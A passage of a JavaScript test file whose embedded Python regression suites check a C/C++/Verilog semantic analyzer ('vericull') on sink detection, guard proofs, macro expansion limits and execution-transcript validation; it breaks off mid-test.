s7_static = "typedef unsigned long size_t;\\nstruct P{int flags; int ops;};\\nstatic void *memset(void *p, int c, size_t n);\\nstatic void *memset(void *p, int c, size_t n);\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nstatic void *memset(void *p, int c, size_t n){ (void)c; (void)n; return p; }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
s7_ext_noop = "typedef unsigned long size_t;\\nstruct P{int flags; int ops;};\\nvoid *memset(void *p, int c, size_t n);\\nvoid *memset(void *p, int c, size_t n);\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nvoid *memset(void *p, int c, size_t n){ (void)c; (void)n; return p; }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
s7_real = "#include <string.h>\\nstruct P{int flags; int ops;};\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
r7_st = cm(s7_static, "b->flags = 0;", sink="b->ops = 1;")
r7_ex = cm(s7_ext_noop, "b->flags = 0;", sink="b->ops = 1;")
r7_ok = cm(s7_real, "b->flags = 0;", sink="b->ops = 1;")
res["r16_m7_memset_redecl_chain_poison"] = (
    len(r7_st["interprocedural"]["sinks_found"]) == 1
    and r7_st["claim_results"][1]["matched_by"] == "none"
    and r7_st["all_claims_satisfied"] is True
    and len(r7_ex["interprocedural"]["sinks_found"]) == 1
    and r7_ex["claim_results"][1]["matched_by"] == "none"
    and r7_ex["all_claims_satisfied"] is True
    and len(r7_ok["interprocedural"]["sinks_found"]) == 1
    and r7_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r7_ok["all_claims_satisfied"] is False
)

# M8: Unselected _Generic default/case association NOT counted as evaluated sink; selected branch IS counted
s8_unsel = "int note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d))return; note(d); }\\nint g(int d){ return _Generic(d, int: 1, default: note(d)); }\\n"
s8_sel   = "int note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d))return; note(d); }\\nint g(double d){ return _Generic(d, int: 1, default: note((int)d)); }\\n"
r8_unsel = cm(s8_unsel, "d < 10", sink="note(d)")
r8_sel   = cm(s8_sel, "d < 10", sink="note(")
res["r16_m8_generic_unselected_branch"] = (
    len(r8_unsel["interprocedural"]["sinks_found"]) == 1
    and r8_unsel["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r8_unsel["all_claims_satisfied"] is False
    and len(r8_sel["interprocedural"]["sinks_found"]) == 2
    and r8_sel["claim_results"][1]["matched_by"] == "none"
    and r8_sel["all_claims_satisfied"] is True
)

# M9: Verilog macro expansion MUST NOT alter quoted string literal contents (paired negative & positive)
v9_str = BT + 'define SECRET 8\\'h5a\\nmodule m; initial $display("' + BT + 'SECRET"); endmodule\\n'
v9_code = BT + 'define SECRET 8\\'h5a\\nmodule m; wire [7:0] y = ' + BT + 'SECRET; endmodule\\n'
r9_str = SEM.analyze_semantic(v9_str, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")
r9_code = SEM.analyze_semantic(v9_code, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")
res["r16_m9_verilog_no_string_macro_expand"] = (
    r9_str["claim_results"][0]["matched_by"] == "none"
    and r9_str["all_claims_satisfied"] is False
    and r9_code["claim_results"][0]["matched_by"] == "literal_active"
    and r9_code["all_claims_satisfied"] is True
)

# M10: Incomplete Verilog macro chain (>32 depth) emits diagnostic AND refuses absence claim certification
chain_lines = [BT + "define M0 8'h5a"]
for _i in range(1, 40):
    chain_lines.append(f"{BT}define M{_i} {BT}M{_i - 1}")
chain_lines.append(f"module m; wire [7:0] y = {BT}M39; endmodule")
v10_deep = "\\n".join(chain_lines) + "\\n"
r10_abs = SEM.analyze_semantic(v10_deep, [{"needle": "8'h5a", "must_be_absent": 1}], lang="verilog")
r10_pos = SEM.analyze_semantic(v10_deep, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")
v10_ok = BT + "define M0 8'h5a\\n" + BT + "define M1 " + BT + "M0\\nmodule m; wire [7:0] y = " + BT + "M1; endmodule\\n"
r10_ok = SEM.analyze_semantic(v10_ok, [{"needle": "8'hff", "must_be_absent": 1}], lang="verilog")
res["r16_m10_verilog_incomplete_expansion_refused"] = (
    any(d.get("code") == "VERILOG_INCOMPLETE_MACRO_EXPANSION" for d in r10_abs["diagnostics"])
    and r10_abs["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
    and r10_abs["all_claims_satisfied"] is False
    and any(d.get("code") == "VERILOG_INCOMPLETE_MACRO_EXPANSION" for d in r10_pos["diagnostics"])
    and r10_pos["all_claims_satisfied"] is False
    and not any(d.get("code") == "VERILOG_INCOMPLETE_MACRO_EXPANSION" for d in r10_ok["diagnostics"])
    and r10_ok["all_claims_satisfied"] is True
)

# M11: Empty-body exponential Verilog macro bomb trips work-visit budget immediately
bomb_lines = [BT + "define B0"]
for _i in range(1, 20):
    bomb_lines.append(f"{BT}define B{_i} {BT}B{_i - 1} {BT}B{_i - 1}")
bomb_lines.append(f"module m; wire y = {BT}B19 1'b0; endmodule")
v11_bomb = "\\n".join(bomb_lines) + "\\n"
m11_raised = False
try:
    SEM.analyze_semantic(v11_bomb, [{"needle": "1'b0", "must_be_absent": 0}], lang="verilog")
except SEM.SemanticError as _exc:
    m11_raised = "SEMANTIC_E_BUDGET" in str(_exc) and "work budget" in str(_exc)
res["r16_m11_verilog_macro_work_budget"] = m11_raised

# L1: AST-supported exits (throw and custom __attribute__((noreturn)) callee) work without spelling filter
sL1_throw = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d)) throw 1; note(d); }\\n"
sL1_noret = "__attribute__((noreturn)) void halt_now(void);\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d)) halt_now(); note(d); }\\n"
sL1_ret   = "void halt_now(void);\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d)) halt_now(); note(d); }\\n"
rL1_th = cm(sL1_throw, "d < 10", lang="cpp")
rL1_nr = cm(sL1_noret, "d < 10")
rL1_rt = cm(sL1_ret, "d < 10")
res["r16_l1_ast_first_exits"] = (
    len(rL1_th["interprocedural"]["sinks_found"]) == 1
    and rL1_th["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and rL1_th["all_claims_satisfied"] is False
    and len(rL1_nr["interprocedural"]["sinks_found"]) == 1
    and rL1_nr["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and rL1_nr["all_claims_satisfied"] is False
    and len(rL1_rt["interprocedural"]["sinks_found"]) == 1
    and rL1_rt["claim_results"][1]["matched_by"] == "none"
    and rL1_rt["all_claims_satisfied"] is True
)

# L3: Exec-witness transcript validator rejects contradictory (stage_level, sanitizer_kind, fault_class) tuples
EMPTY_SHA = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
valid_tr = [{
    "run_index": 0, "target_started": True, "infra_error": False, "exit_code": 1,
    "timed_out": False, "reproduced_fault": True, "sanitizer_attributed": False,
    "sanitizer_kind": "NONZERO_EXIT", "fault_class": "exit-1", "stage_level": 3,
    "stdout_bytes": 0, "stderr_bytes": 0, "stdout_truncated": False, "stderr_truncated": False,
    "stdout_sha256": EMPTY_SHA, "stderr_sha256": EMPTY_SHA,
}]
bad_tr_clean = copy.deepcopy(valid_tr)
bad_tr_clean[0]["sanitizer_kind"] = "HARNESS_ASSERT"
bad_tr_clean[0]["fault_class"] = "clean"
bad_tr_sig = copy.deepcopy(valid_tr)
bad_tr_sig[0]["sanitizer_kind"] = "SIGNAL"
bad_tr_sig[0]["fault_class"] = "signal-11"
bad_tr_s4 = copy.deepcopy(valid_tr)
bad_tr_s4[0].update({"exit_code": 77, "sanitizer_attributed": True, "sanitizer_kind": "ASan", "fault_class": "bogus-class", "stage_level": 4})
ok_err, _, _, _ = EW._validate_transcript_list(valid_tr, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
e1, _, _, _ = EW._validate_transcript_list(bad_tr_clean, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
e2, _, _, _ = EW._validate_transcript_list(bad_tr_sig, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
e3, _, _, _ = EW._validate_transcript_list(bad_tr_s4, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
res["r16_l3_exec_witness_tuple_validation"] = (ok_err == "") and bool(e1) and bool(e2) and bool(e3)

print(json.dumps(res))
`));
  const expectedR16Keys = [
    "r16_m1_cpp_conversion_and_try_sinks",
    "r16_m2_virtual_headers_in_preproc",
    "r16_m3_hex_unsuffixed_uint_wrap",
    "r16_m4_nested_sink_arg_call_mutation",
    "r16_m5_volatile_stability",
    "r16_m6_memset_sink_field_invalidation",
    "r16_m7_memset_redecl_chain_poison",
    "r16_m8_generic_unselected_branch",
    "r16_m9_verilog_no_string_macro_expand",
    "r16_m10_verilog_incomplete_expansion_refused",
    "r16_m11_verilog_macro_work_budget",
    "r16_l1_ast_first_exits",
    "r16_l3_exec_witness_tuple_validation",
  ];
  for (const k of expectedR16Keys) {
    assert.equal(out[k], true, `R16 regression failed: ${k}`);
  }
});

test("Phase 18 Review R17 regression suite (R17-M1..M12, R17-L1..L2 paired controls & independent assertions)", () => {
  const out = JSON.parse(py(`
import copy, json
from vericull import semantic as SEM
from vericull import exec_witness as EW

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: C++ namespace-scope dynamic initializer & explicit ClassTemplateSpecializationDecl sinks inventoried
s1_dyn_bad = "int note(int);\\nint ok(int x){return x<10;}\\nint d = 99;\\nint g_init = note(d);\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s1_spec_bad = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\ntemplate<class T> struct Box { void h(int d){ if(!ok(d))return; note(d); } };\\ntemplate<> struct Box<int> { void h(int d){ note(d); } };\\n"
s1_spec_ok  = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\ntemplate<class T> struct Box { void h(int d){ if(!ok(d))return; note(d); } };\\ntemplate<> struct Box<int> { void h(int d){ if(!ok(d))return; note(d); } };\\n"
r1d = cm(s1_dyn_bad, "d < 10", lang="cpp", sink="note(d)")
r1sb = cm(s1_spec_bad, "d < 10", lang="cpp")
r1so = cm(s1_spec_ok, "d < 10", lang="cpp")
res["r17_m1_cpp_varinit_and_explicit_spec"] = (
    len(r1d["interprocedural"]["sinks_found"]) == 2
    and r1d["claim_results"][1]["matched_by"] == "none"
    and r1d["all_claims_satisfied"] is True
    and len(r1sb["interprocedural"]["sinks_found"]) == 3
    and r1sb["claim_results"][1]["matched_by"] == "none"
    and r1sb["all_claims_satisfied"] is True
    and len(r1so["interprocedural"]["sinks_found"]) == 3
    and r1so["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r1so["all_claims_satisfied"] is False
)

# M2: Virtual <limits.h> defines CHAR_BIT (8) AND undefined macros in #if trigger -Wundef refusal
s2_cb_bad = "#include <limits.h>\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if CHAR_BIT == 8\\nvoid g(int d){ note(d); }\\n#endif\\n"
s2_cb_ok  = "#include <limits.h>\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if CHAR_BIT == 8\\nvoid g(int d){ if(!ok(d))return; note(d); }\\n#endif\\n"
s2_undef  = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if UNKNOWN_TARGET_MACRO > 0\\nvoid g(int d){ note(d); }\\n#endif\\n"
r2b = cm(s2_cb_bad, "d < 10")
r2o = cm(s2_cb_ok, "d < 10")
r2u = cm(s2_undef, "d < 10")
res["r17_m2_limits_char_bit_and_wundef"] = (
    len(r2b["interprocedural"]["sinks_found"]) == 2
    and r2b["claim_results"][1]["matched_by"] == "none"
    and r2b["all_claims_satisfied"] is True
    and len(r2o["interprocedural"]["sinks_found"]) == 2
    and r2o["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r2o["all_claims_satisfied"] is False
    and any(d.get("code") == "C_PREPROC_UNDEF_CONDITIONAL" for d in r2u["diagnostics"])
    and r2u["claim_results"][1]["matched_by"] == "incomplete_macro_expansion_refused"
    and r2u["all_claims_satisfied"] is False
)

# M3: Claim-side named constants reflect ONLY active source definitions (no hardcoded INT_MAX)
s3_def_big = "#define INT_MAX 0\\nvoid note(int);\\nint ok(int x){return x < 2147483647;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s3_def_zero = "#define INT_MAX 0\\nvoid note(int);\\nint ok(int x){return x < 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s3_enum_zero = "enum { INT_MAX = 0 };\\nvoid note(int);\\nint ok(int x){return x < 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r3_bad = cm(s3_def_big, "d < INT_MAX")
r3_ok  = cm(s3_def_zero, "d < INT_MAX")
r3_en  = cm(s3_enum_zero, "d < INT_MAX")
res["r17_m3_source_defined_named_consts"] = (
    len(r3_bad["interprocedural"]["sinks_found"]) == 1
    and r3_bad["claim_results"][1]["matched_by"] == "none"
    and r3_bad["all_claims_satisfied"] is True
    and len(r3_ok["interprocedural"]["sinks_found"]) == 1
    and r3_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r3_ok["all_claims_satisfied"] is False
    and len(r3_en["interprocedural"]["sinks_found"]) == 1
    and r3_en["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r3_en["all_claims_satisfied"] is False
)

# M4: User-defined malloc() in sink arg MUST NOT be exempted by spelling
s4_bad = "int d;\\nint malloc(){ d = 20; return 0; }\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(){if(!ok(d))return; note((malloc(), d));}\\n"
s4_ok  = "int d;\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(){if(!ok(d))return; note(d);}\\n"
r4b = cm(s4_bad, "d < 10", lang="cpp", sink="note((malloc(), d));")
r4o = cm(s4_ok, "d < 10", lang="cpp", sink="note(d);")
res["r17_m4_no_malloc_spelling_exemption"] = (
    len(r4b["interprocedural"]["sinks_found"]) == 1
    and r4b["claim_results"][1]["matched_by"] == "none"
    and r4b["all_claims_satisfied"] is True
    and len(r4o["interprocedural"]["sinks_found"]) == 1
    and r4o["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r4o["all_claims_satisfied"] is False
)

# M5: Parenthesized field write (b->flags)=5 invalidates b->flags = 0 while preserving untouched sibling b->other = 0
s5 = "#include <string.h>\\nstruct P{int flags; int other;};\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct P *b){ r(b); (b->flags)=5; }\\n"
r5_over = cm(s5, "b->flags = 0;", sink="(b->flags)=5;")
r5_sib  = cm(s5, "b->other = 0;", sink="(b->flags)=5;")
res["r17_m5_paren_field_invalidation"] = (
    len(r5_over["interprocedural"]["sinks_found"]) == 1
    and r5_over["claim_results"][1]["matched_by"] == "none"
    and r5_over["all_claims_satisfied"] is True
    and len(r5_sib["interprocedural"]["sinks_found"]) == 1
    and r5_sib["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r5_sib["all_claims_satisfied"] is False
)

# M6: Union overlapping member write invalidates sibling member after memset
s6_c = "#include <string.h>\\nunion U{int flags; int other;};\\nvoid r(union U *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(union U *b){ r(b); b->other = 5; }\\n"
s6_cpp = "#include <cstring>\\nunion U{int flags; int other;};\\nvoid r(U *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(U *b){ r(b); b->other = 5; }\\n"
r6c = cm(s6_c, "b->flags = 0;", lang="c", sink="b->other = 5;")
r6p = cm(s6_cpp, "b->flags = 0;", lang="cpp", sink="b->other = 5;")
res["r17_m6_union_overlap_invalidation"] = (
    len(r6c["interprocedural"]["sinks_found"]) == 1
    and r6c["claim_results"][1]["matched_by"] == "none"
    and r6c["all_claims_satisfied"] is True
    and len(r6p["interprocedural"]["sinks_found"]) == 1
    and r6p["claim_results"][1]["matched_by"] == "none"
    and r6p["all_claims_satisfied"] is True
)

# M7: Assembler-label redirected memset (__asm__("custom_fill")) poisoned
s7_asm = 'typedef unsigned long size_t;\\nstruct P{int flags; int ops;};\\nvoid *memset(void *, int, size_t) __asm__("custom_fill");\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n'
r7_asm = cm(s7_asm, "b->flags = 0;", sink="b->ops = 1;")
res["r17_m7_asm_label_memset_poisoned"] = (
    len(r7_asm["interprocedural"]["sinks_found"]) == 1
    and r7_asm["claim_results"][1]["matched_by"] == "none"
    and r7_asm["all_claims_satisfied"] is True
)

# M8: noreturn on callback parameter MUST NOT classify enclosing returning function as noreturn
s8_bad = "void cb_noop(void (*cb)(void) __attribute__((noreturn))) { (void)cb; }\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d)) cb_noop(0); note(d); }\\n"
r8_bad = cm(s8_bad, "d < 10")
res["r17_m8_noreturn_param_not_fn"] = (
    len(r8_bad["interprocedural"]["sinks_found"]) == 1
    and r8_bad["claim_results"][1]["matched_by"] == "none"
    and r8_bad["all_claims_satisfied"] is True
)

# M9: Backslash-continued multiline Verilog string preserves quote state across newline
v9_cont = BT + 'define VAL 425\\nmodule m; initial $display("line1 \\\\\\n' + BT + 'VAL"); endmodule\\n'
v9_code = BT + 'define VAL 425\\nmodule m; wire [9:0] x = ' + BT + 'VAL; endmodule\\n'
r9c = SEM.analyze_semantic(v9_cont, [{"needle": "425", "must_be_absent": 0}], lang="verilog")
r9o = SEM.analyze_semantic(v9_code, [{"needle": "425", "must_be_absent": 0}], lang="verilog")
res["r17_m9_verilog_continued_string"] = (
    r9c["claim_results"][0]["matched_by"] == "none"
    and r9c["all_claims_satisfied"] is False
    and r9o["claim_results"][0]["matched_by"] == "literal_active"
    and r9o["all_claims_satisfied"] is True
)

# M10: Unsupported function-like Verilog macro marks incomplete and refuses false absence
v10_fn = BT + "define INC(x) (x + 1)\\nmodule m; wire [9:0] y = " + BT + "INC(424); endmodule\\n"
r10_fn = SEM.analyze_semantic(v10_fn, [{"needle": "425", "must_be_absent": 1}], lang="verilog")
res["r17_m10_verilog_funclike_incomplete"] = (
    any(d.get("code") == "VERILOG_INCOMPLETE_MACRO_EXPANSION" for d in r10_fn["diagnostics"])
    and r10_fn["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
    and r10_fn["all_claims_satisfied"] is False
)

# M11: Discarded if constexpr(false) branch NOT counted as evaluated sink; active branch IS counted
s11_disc = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d))return; note(d); if constexpr (false) { note(d); } }\\n"
s11_act  = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d))return; note(d); }\\nvoid g(int d){ if constexpr (true) { note(d); } }\\n"
r11d = cm(s11_disc, "d < 10", lang="cpp")
r11a = cm(s11_act, "d < 10", lang="cpp")
res["r17_m11_if_constexpr_discarded_branch"] = (
    len(r11d["interprocedural"]["sinks_found"]) == 1
    and r11d["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r11d["all_claims_satisfied"] is False
    and len(r11a["interprocedural"]["sinks_found"]) == 2
    and r11a["claim_results"][1]["matched_by"] == "none"
    and r11a["all_claims_satisfied"] is True
)

# M12: Unrelated file-scope volatile int d MUST NOT leak to nonvolatile parameter int d
s12_ok  = "extern volatile int d;\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s12_bad = "extern volatile int d;\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(void){ if(!ok(d))return; note(d); }\\n"
r12o = cm(s12_ok, "d < 10")
r12b = cm(s12_bad, "d < 10")
res["r17_m12_scoped_volatile_decl_identity"] = (
    len(r12o["interprocedural"]["sinks_found"]) == 1
    and r12o["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r12o["all_claims_satisfied"] is False
    and len(r12b["interprocedural"]["sinks_found"]) == 1
    and r12b["claim_results"][1]["matched_by"] == "none"
    and r12b["all_claims_satisfied"] is True
)

# L1: Output-limit transcript requires exact exit_code == -9 AND exact empty-stream SHA-256 on 0-byte stderr
EMPTY_SHA = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
NONEMPTY_SHA = "1" * 64
base_ol = [{
    "run_index": 0, "target_started": True, "infra_error": True, "exit_code": -9,
    "timed_out": False, "reproduced_fault": False, "sanitizer_attributed": False,
    "sanitizer_kind": "INFRA_OUTPUT_LIMIT", "fault_class": "runner-stream-cap-killed", "stage_level": 0,
    "stdout_bytes": EW.MAX_STREAM_BYTES, "stderr_bytes": 0, "stdout_truncated": True, "stderr_truncated": False,
    "stdout_sha256": NONEMPTY_SHA, "stderr_sha256": EMPTY_SHA,
}]
bad_ol = copy.deepcopy(base_ol)
bad_ol[0]["exit_code"] = 0
e_ok, _, _, _ = EW._validate_transcript_list(base_ol, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
e_bad, _, _, _ = EW._validate_transcript_list(bad_ol, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
res["r17_l1_output_limit_exit_code_neg9"] = (e_ok == "") and bool(e_bad)

print(json.dumps(res))
`));
  const expectedR17Keys = [
    "r17_m1_cpp_varinit_and_explicit_spec",
    "r17_m2_limits_char_bit_and_wundef",
    "r17_m3_source_defined_named_consts",
    "r17_m4_no_malloc_spelling_exemption",
    "r17_m5_paren_field_invalidation",
    "r17_m6_union_overlap_invalidation",
    "r17_m7_asm_label_memset_poisoned",
    "r17_m8_noreturn_param_not_fn",
    "r17_m9_verilog_continued_string",
    "r17_m10_verilog_funclike_incomplete",
    "r17_m11_if_constexpr_discarded_branch",
    "r17_m12_scoped_volatile_decl_identity",
    "r17_l1_output_limit_exit_code_neg9",
  ];
  for (const k of expectedR17Keys) {
    assert.equal(out[k], true, `R17 regression failed: ${k}`);
  }
});

test("Phase 18 Review R18 regression suite (R18-M1..M14, R18-L1..L2 compiler-exact paired controls)", () => {
  const out = JSON.parse(py(`
import copy, json
from vericull import semantic as SEM
from vericull import exec_witness as EW

res = {}
BT = chr(96)
EMPTY_SHA = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Used default argument sink AND instantiated VarTemplateSpecializationDecl sink inventoried
s1_def = "int note(int);\\nint ok(int x){return x<10;}\\nint d = 99;\\nvoid g(int a, int x = note(d)) { (void)a; (void)x; }\\nvoid f(int d){ if(!ok(d))return; note(d); g(d); }\\n"
s1_vt  = "int note(int);\\nint ok(int x){return x<10;}\\nint d = 99;\\ntemplate<class T> int vt = note(d);\\nint use_vt = vt<int>;\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
r1_def = cm(s1_def, "d < 10", lang="cpp", sink="note(d)")
r1_vt  = cm(s1_vt, "d < 10", lang="cpp", sink="note(d)")
res["r18_m1_default_arg_and_var_template"] = (
    len(r1_def["interprocedural"]["sinks_found"]) == 2
    and r1_def["claim_results"][1]["matched_by"] == "none"
    and r1_def["all_claims_satisfied"] is True
    and len(r1_vt["interprocedural"]["sinks_found"]) == 2
    and r1_vt["claim_results"][1]["matched_by"] == "none"
    and r1_vt["all_claims_satisfied"] is True
)

# M2 / R19-L3: Real host <limits.h>/<stdint.h> match host Clang dynamically (no hardcoded host MB_LEN_MAX)
import re as _re_m2, subprocess as _sp_m2
_mb_dm = _sp_m2.check_output([SEM._resolve_host_clang() if sys.platform.startswith("linux") else "/usr/bin/clang", "-std=c11", "-E", "-dM", "-x", "c", "-"], input=b"#include <limits.h>\\n").decode()
_mb_m = _re_m2.search(r"^#define\\s+MB_LEN_MAX\\s+([0-9]+)", _mb_dm, _re_m2.MULTILINE)
assert _mb_m, "host clang must define MB_LEN_MAX"
_host_mb = _mb_m.group(1)
s2_mb = f"#include <limits.h>\\nvoid note(int);\\nint ok(int x){{return x<10;}}\\nvoid f(int d){{if(!ok(d))return; note(d);}}\\n#if MB_LEN_MAX == {_host_mb}\\nvoid g(int d){{ note(d); }}\\n#endif\\n"
s2_fi = "#include <stdint.h>\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if defined(INT_FAST16_MAX)\\nvoid g(int d){ note(d); }\\n#endif\\n"
r2_mb = cm(s2_mb, "d < 10")
r2_fi = cm(s2_fi, "d < 10")
res["r18_m2_host_abi_limits_and_stdint"] = (
    len(r2_mb["interprocedural"]["sinks_found"]) == 2
    and r2_mb["claim_results"][1]["matched_by"] == "none"
    and len(r2_fi["interprocedural"]["sinks_found"]) == 2
    and r2_fi["claim_results"][1]["matched_by"] == "none"
)

# M3: Pinned C11 (__STDC_VERSION__ == 201112L) and C++17 (__cplusplus == 201703L)
s3_c11 = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if __STDC_VERSION__ == 201112L\\nvoid g(int d){ note(d); }\\n#endif\\n"
s3_cpp = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if __cplusplus == 201703L\\nvoid g(int d){ note(d); }\\n#endif\\n"
r3_c11 = cm(s3_c11, "d < 10", lang="c")
r3_cpp = cm(s3_cpp, "d < 10", lang="cpp")
res["r18_m3_pinned_c11_and_cpp17"] = (
    len(r3_c11["interprocedural"]["sinks_found"]) == 2
    and r3_c11["claim_results"][1]["matched_by"] == "none"
    and len(r3_cpp["interprocedural"]["sinks_found"]) == 2
    and r3_cpp["claim_results"][1]["matched_by"] == "none"
)

# M4: Incomplete C -Wundef conditional refuses absence claim certification (not just helper proof)
s4_un = "#if UNDEF_MACRO_XYZ > 0\\nint secret_sink = 1;\\n#endif\\nint ok = 0;\\n"
r4_un = SEM.analyze_semantic(s4_un, [{"needle": "secret_sink", "must_be_absent": 1}], lang="c")
res["r18_m4_wundef_refuses_absence"] = (
    any(d.get("code") == "C_PREPROC_UNDEF_CONDITIONAL" for d in r4_un["diagnostics"])
    and r4_un["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
    and r4_un["all_claims_satisfied"] is False
)

# M5: Left-associative macro arithmetic (12 - 5 - 3 == 4, NOT 10)
s5_bad = "#define LIMIT (12 - 5 - 3)\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s5_ok  = "#define LIMIT (12 - 5 - 3)\\nvoid note(int);\\nint ok(int x){return x < 4;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r5_bad = cm(s5_bad, "d < LIMIT")
r5_ok  = cm(s5_ok, "d < LIMIT")
res["r18_m5_left_assoc_macro_arith"] = (
    len(r5_bad["interprocedural"]["sinks_found"]) == 1
    and r5_bad["claim_results"][1]["matched_by"] == "none"
    and r5_bad["all_claims_satisfied"] is True
    and len(r5_ok["interprocedural"]["sinks_found"]) == 1
    and r5_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r5_ok["all_claims_satisfied"] is False
)

# M6: Local enum shadows file-scope enum AND post-function #define does NOT retroactively override earlier enum
s6_loc_bad = "enum { LIMIT = 10 };\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){ enum { LIMIT = 1 }; if(!ok(d))return; note(d); }\\n"
s6_loc_ok  = "enum { LIMIT = 10 };\\nvoid note(int);\\nint ok(int x){return x < 1;}\\nvoid f(int d){ enum { LIMIT = 1 }; if(!ok(d))return; note(d); }\\n"
s6_post_bad = "enum { LIMIT = 2 };\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n#define LIMIT 10\\n"
s6_post_ok  = "enum { LIMIT = 2 };\\nvoid note(int);\\nint ok(int x){return x < 2;}\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n#define LIMIT 10\\n"
res["r18_m6_scoped_named_constants"] = (
    cm(s6_loc_bad, "d < LIMIT")["claim_results"][1]["matched_by"] == "none"
    and cm(s6_loc_ok, "d < LIMIT")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s6_post_bad, "d < LIMIT")["claim_results"][1]["matched_by"] == "none"
    and cm(s6_post_ok, "d < LIMIT")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M7: Implicit enumerator value (enum { OTHER=9, LIMIT }; -> LIMIT == 10)
s7_imp = "enum { OTHER = 9, LIMIT };\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
r7_imp = cm(s7_imp, "d < LIMIT")
res["r18_m7_implicit_enumerator"] = (
    len(r7_imp["interprocedural"]["sinks_found"]) == 1
    and r7_imp["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
